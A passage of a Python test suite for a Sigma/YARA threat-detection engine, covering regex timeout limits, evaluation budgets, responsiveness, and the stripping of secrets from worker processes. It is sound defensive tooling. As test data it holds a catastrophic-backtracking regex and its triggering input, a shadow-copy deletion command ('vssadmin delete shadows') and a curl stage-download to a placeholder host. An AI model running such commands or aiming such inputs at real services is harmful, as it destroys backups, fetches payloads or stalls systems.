    monkeypatch.setattr(engine, "_check_regex_safety", lambda _p: None)

    spawned: list[subprocess.Popen[Any]] = []
    real_popen = subprocess.Popen

    def _tracking_popen(*args: Any, **kwargs: Any) -> subprocess.Popen[Any]:
        proc = real_popen(*args, **kwargs)
        spawned.append(proc)
        return proc

    monkeypatch.setattr(engine.subprocess, "Popen", _tracking_popen)

    evil_rule = {
        "title": "Catastrophic ReDoS Timeout Test",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine|re": r"(a+)+b"},
            "condition": "selection",
        },
    }
    evil_payload = "a" * 35 + "!"

    t0 = time.monotonic()
    res = engine.eval_sigma_events(
        evil_rule,
        [{"CommandLine": evil_payload}],
        match_timeout_ms=100,
        timeout_ms=400,
    )
    wall = time.monotonic() - t0

    assert res["ok"] is True
    assert res["timed_out"] is True
    assert res["regex_timeouts"] >= 1
    assert res["matched_count"] == 0
    assert res["evaluated_events"] == 1
    assert res["skipped_events"] == 0
    assert res["match_timeout_ms"] == 100
    assert res["budget_ms"] == 400
    assert res["elapsed_ms"] > 0
    assert any("timed out" in w.lower() for w in res["warnings"])
    assert wall < 1.5
    _assert_all_workers_reaped(spawned)

    # Same catastrophic pattern across 10 events must NOT be retried after first timeout.
    spawned.clear()
    t1 = time.monotonic()
    res_multi = engine.eval_sigma_events(
        evil_rule,
        [{"CommandLine": evil_payload} for _ in range(10)],
        match_timeout_ms=100,
        timeout_ms=600,
    )
    wall_multi = time.monotonic() - t1

    assert res_multi["ok"] is True
    assert res_multi["timed_out"] is True
    assert res_multi["regex_timeouts"] == 1
    assert res_multi["matched_count"] == 0
    assert res_multi["evaluated_events"] == 10
    assert wall_multi < 1.0
    _assert_all_workers_reaped(spawned)


def test_total_evaluation_budget_across_events_and_max_regex_timeouts(monkeypatch):
    """Total wall-clock budget and MAX_REGEX_TIMEOUTS_PER_EVAL both bound multi-event evaluation."""
    monkeypatch.setattr(engine, "_check_regex_safety", lambda _p: None)

    spawned: list[subprocess.Popen[Any]] = []
    real_popen = subprocess.Popen

    def _tracking_popen(*args: Any, **kwargs: Any) -> subprocess.Popen[Any]:
        proc = real_popen(*args, **kwargs)
        spawned.append(proc)
        return proc

    monkeypatch.setattr(engine.subprocess, "Popen", _tracking_popen)

    multi_evil_rule = {
        "title": "Budget Exhaustion Multi-Pattern Rule",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {
                "User": "attacker",
                "CommandLine|re": [
                    r"(a+)+b",
                    r"(a+)+c",
                    r"(a+)+d",
                    r"(a+)+e",
                ],
            },
            "condition": "selection",
        },
    }
    events = [
        {"User": "benign", "CommandLine": "echo hello"},
        {"User": "benign", "CommandLine": "ls -la"},
    ] + [{"User": "attacker", "CommandLine": "a" * 35 + "!"} for _ in range(38)]
    assert len(events) == 40

    # Part A: Wall-clock budget exhaustion (timeout_ms=150, match_timeout_ms=80)
    t0 = time.monotonic()
    res = json.loads(
        tools.eval_events_tool(
            {
                "rule": multi_evil_rule,
                "events": events,
                "timeout_ms": 150,
                "match_timeout_ms": 80,
            }
        )
    )
    wall = time.monotonic() - t0

    assert res["ok"] is True
    assert res["timed_out"] is True
    assert res["budget_exceeded"] is True
    assert 0 < res["evaluated_events"] < 40
    assert res["evaluated_count"] == res["evaluated_events"]
    assert res["skipped_events"] > 0
    assert res["evaluated_events"] + res["skipped_events"] == 40
    assert res["budget_ms"] == 150
    assert res["match_timeout_ms"] == 80
    assert wall < 1.5
    _assert_all_workers_reaped(spawned)

    # Part B: MAX_REGEX_TIMEOUTS_PER_EVAL (3) aborts early even when total wall budget is generous
    spawned.clear()
    t1 = time.monotonic()
    res_cap = engine.eval_sigma_events(
        multi_evil_rule,
        events,
        timeout_ms=2000,
        match_timeout_ms=60,
    )
    wall_cap = time.monotonic() - t1

    assert res_cap["ok"] is True
    assert res_cap["timed_out"] is True
    assert res_cap["budget_exceeded"] is True
    assert res_cap["regex_timeouts"] == engine.MAX_REGEX_TIMEOUTS_PER_EVAL
    assert res_cap["evaluated_events"] < 40
    assert res_cap["skipped_events"] > 0
    assert wall_cap < 1.5
    _assert_all_workers_reaped(spawned)


def test_gateway_responsive_during_and_after_regex_timeout(monkeypatch, tmp_path):
    """Gateway handles concurrent and immediate post-timeout tool/command calls without stalling."""
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    monkeypatch.setattr(engine, "_check_regex_safety", lambda _p: None)

    evil_rule = {
        "title": "Slow Regex",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine|re": r"(a+)+b"},
            "condition": "selection",
        },
    }
    wildcard_rule = {
        "title": "Wildcard Rule",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine": "*vssadmin*shadows*"},
            "condition": "selection",
        },
    }
    valid_regex_rule = {
        "title": "Valid Regex Rule",
        "logsource": {"product": "linux"},
        "detection": {
            "selection": {"CommandLine|re": r"curl\s+https?://example\.invalid/\w+"},
            "condition": "selection",
        },
    }
    yara_rule = (
        'import "vt"\n'
        "rule Responsive_Check {\n"
        '    meta:\n        author = "sec"\n        description = "Responsiveness check"\n'
        '    strings:\n        $s = "suspicious_marker" ascii\n'
        "    condition:\n        $s\n"
        "}\n"
    )

    timeout_holder: dict[str, Any] = {}
    started_evt = threading.Event()

    def _run_catastrophic() -> None:
        started_evt.set()
        timeout_holder["res"] = engine.eval_sigma_events(
            evil_rule,
            [{"CommandLine": "a" * 35 + "!"}],
            match_timeout_ms=150,
            timeout_ms=400,
        )

    bg = threading.Thread(target=_run_catastrophic)
    bg.start()
    assert started_evt.wait(timeout=1.0)

    # Concurrent calls on another thread while catastrophic worker is running/timing out
    t_conc = time.monotonic()
    conc_wc = engine.eval_sigma_events(
        wildcard_rule, [{"CommandLine": "vssadmin delete shadows /all"}]
    )
    conc_yara = engine.validate_yara(yara_rule)
    conc_stats = tools.handle_slash_command("stats")
    conc_elapsed = time.monotonic() - t_conc

    assert conc_wc["ok"] is True and conc_wc["matched_indices"] == [0]
    assert conc_yara["valid"] is True
    assert "Hermes Threat Rules" in conc_stats
    assert conc_elapsed < 1.0

    bg.join(timeout=2.0)
    assert not bg.is_alive()
    assert timeout_holder["res"]["ok"] is True
    assert timeout_holder["res"]["timed_out"] is True

    # Immediate sequential calls right after the timeout
    t_post = time.monotonic()
    post_re = json.loads(
        tools.eval_events_tool(
            {
                "rule": valid_regex_rule,
                "events": [
                    {"CommandLine": "curl https://example.invalid/stage1"},
                    {"CommandLine": "echo benign"},
                ],
            }
        )
    )
    post_wc = json.loads(
        tools.eval_events_tool(
            {
                "rule": wildcard_rule,
                "events": [{"CommandLine": "vssadmin delete shadows"}],
            }
        )
    )
    post_yara = json.loads(tools.validate_yara_tool({"rule": yara_rule}))
    post_stats = tools.handle_slash_command("stats")
    post_elapsed = time.monotonic() - t_post

    assert post_re["ok"] is True
    assert post_re["timed_out"] is False
    assert post_re["matched_indices"] == [0]
    assert post_wc["ok"] is True and post_wc["matched_indices"] == [0]
    assert post_yara["ok"] is True and post_yara["valid"] is True
    assert "eval_budget_ms=" in post_stats
    assert post_elapsed < 1.0


def test_non_regex_zero_worker_spawn_total_budget_env_scrub_and_clamping(monkeypatch):
    """Non-|re rules spawn zero workers, still obey total budget, worker env strips secrets, params clamp."""

    def _forbid_popen(*_args: Any, **_kwargs: Any) -> Any:
        raise AssertionError("subprocess.Popen must NOT be spawned for non-|re Sigma rules")

    monkeypatch.setattr(engine.subprocess, "Popen", _forbid_popen)

    non_re_rule = {
        "title": "Non-Regex Mixed Modifiers",
        "logsource": {"product": "linux"},
        "detection": {
            "sel": {
                "cmd|contains": "curl",
                "host": "*prod*",
                "ip|cidr": "10.0.0.0/8",
                "port|gt": 1000,
                "tag|exists": True,
            },
            "condition": "sel",
        },
    }
    res_ok = engine.eval_sigma_events(
        non_re_rule,
        [
            {"cmd": "curl https://example.invalid", "host": "web-prod-1", "ip": "10.1.2.3", "port": 4444, "tag": "x"},
            {"cmd": "ls", "host": "dev", "ip": "192.168.1.1", "port": 80, "tag": "y"},
        ],
    )
    assert res_ok["ok"] is True
    assert res_ok["matched_indices"] == [0]
    assert res_ok["timed_out"] is False
    assert res_ok["budget_exceeded"] is False
    assert res_ok["regex_timeouts"] == 0
    assert res_ok["evaluated_events"] == 2
    assert res_ok["skipped_events"] == 0

    # Tool parameter clamping (never allow unbounded timeouts via tool args)
    res_clamped_hi = json.loads(
        tools.eval_events_tool(
            {
                "rule": non_re_rule,
                "events": [{"cmd": "ls"}],
                "timeout_ms": 999_999,
                "match_timeout_ms": 999_999,
            }
        )
    )
    assert res_clamped_hi["ok"] is True
    assert res_clamped_hi["budget_ms"] == engine.MAX_EVAL_BUDGET_MS
    assert res_clamped_hi["match_timeout_ms"] == engine.MAX_REGEX_MATCH_TIMEOUT_MS

    res_clamped_lo = json.loads(
        tools.eval_events_tool(
            {
                "rule": non_re_rule,
                "events": [{"cmd": "ls"}],
                "timeout_ms": 1,
                "match_timeout_ms": 1,
            }
        )
    )
    assert res_clamped_lo["ok"] is True
    assert res_clamped_lo["budget_ms"] == engine.MIN_EVAL_BUDGET_MS
    assert res_clamped_lo["match_timeout_ms"] == engine.MIN_REGEX_MATCH_TIMEOUT_MS

    # Total budget enforcement for non-|re rules across 40 events (deterministic stepped clock)
    fake_now = [100.0]

    def _stepped_monotonic() -> float:
        val = fake_now[0]
        fake_now[0] += 0.015  # 15 ms per check -> 50 ms budget expires after a few events
        return val

    monkeypatch.setattr(engine.time, "monotonic", _stepped_monotonic)
    res_budget = engine.eval_sigma_events(
        non_re_rule,
        [{"cmd": "curl", "host": "prod", "ip": "10.0.0.1", "port": 2000, "tag": "t"} for _ in range(40)],
        timeout_ms=50,
    )
    assert res_budget["ok"] is True
    assert res_budget["budget_exceeded"] is True
    assert res_budget["timed_out"] is True
    assert res_budget["regex_timeouts"] == 0
    assert res_budget["evaluated_events"] < 40
    assert res_budget["skipped_events"] > 0
    assert res_budget["evaluated_events"] + res_budget["skipped_events"] == 40

    # Worker environment scrubbing strips host secrets
    synth_api = "tok_" + "secret_" + "value_9876543210"
    monkeypatch.setenv("OPENAI_API_KEY", synth_api)
    monkeypatch.setenv("HERMES_INTERNAL_SECRET", synth_api)
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", synth_api)
    worker_env = engine._minimal_worker_env()
    assert worker_env.get("PYTHONUTF8") == "1"
    assert "OPENAI_API_KEY" not in worker_env
    assert "HERMES_INTERNAL_SECRET" not in worker_env
    assert "AWS_SECRET_ACCESS_KEY" not in worker_env
    assert synth_api not in worker_env.values()
    if "PATH" in os.environ:
        assert worker_env.get("PATH") == os.environ["PATH"]

    # Static ReDoS pre-filter catches conditional backreferences and nullable quantified alternations
    assert engine._check_regex_safety(r"(?(1)a+|b+)") is not None
    assert engine._check_regex_safety(r"(a|b?)+") is not None


def test_regex_worker_protocol_direct_eof_and_errors():
    """Directly verify `_regex_worker.py` line-delimited JSON protocol and clean EOF exit."""
    worker_script = REPO_ROOT / "_regex_worker.py"
    assert worker_script.is_file()

    requests_lines = [
        json.dumps({"pattern": r"hello\s+world", "flags": 0, "text": "say hello   world"}),
        json.dumps({"pattern": r"HELLO", "flags": 2, "text": "hello"}),  # re.IGNORECASE == 2
        json.dumps({"pattern": r"xyz", "flags": 0, "text": "abc"}),
        json.dumps({"pattern": r"[unclosed", "flags": 0, "text": "abc"}),
        "{not valid json",
    ]
    proc = subprocess.run(
        [sys.executable, "-I", "-B", str(worker_script)],
        input="\n".join(requests_lines) + "\n",
        text=True,
        capture_output=True,
        env=engine._minimal_worker_env(),
        timeout=5.0,
        check=False,
    )
    assert proc.returncode == 0
    lines = [json.loads(ln) for ln in proc.stdout.strip().splitlines()]
    assert len(lines) == 5
    assert lines[0] == {"ok": True, "matched": True}
    assert lines[1] == {"ok": True, "matched": True}
    assert lines[2] == {"ok": True, "matched": False}
    assert lines[3]["ok"] is False and "error" in lines[3]
    assert lines[4]["ok"] is False and "error" in lines[4]
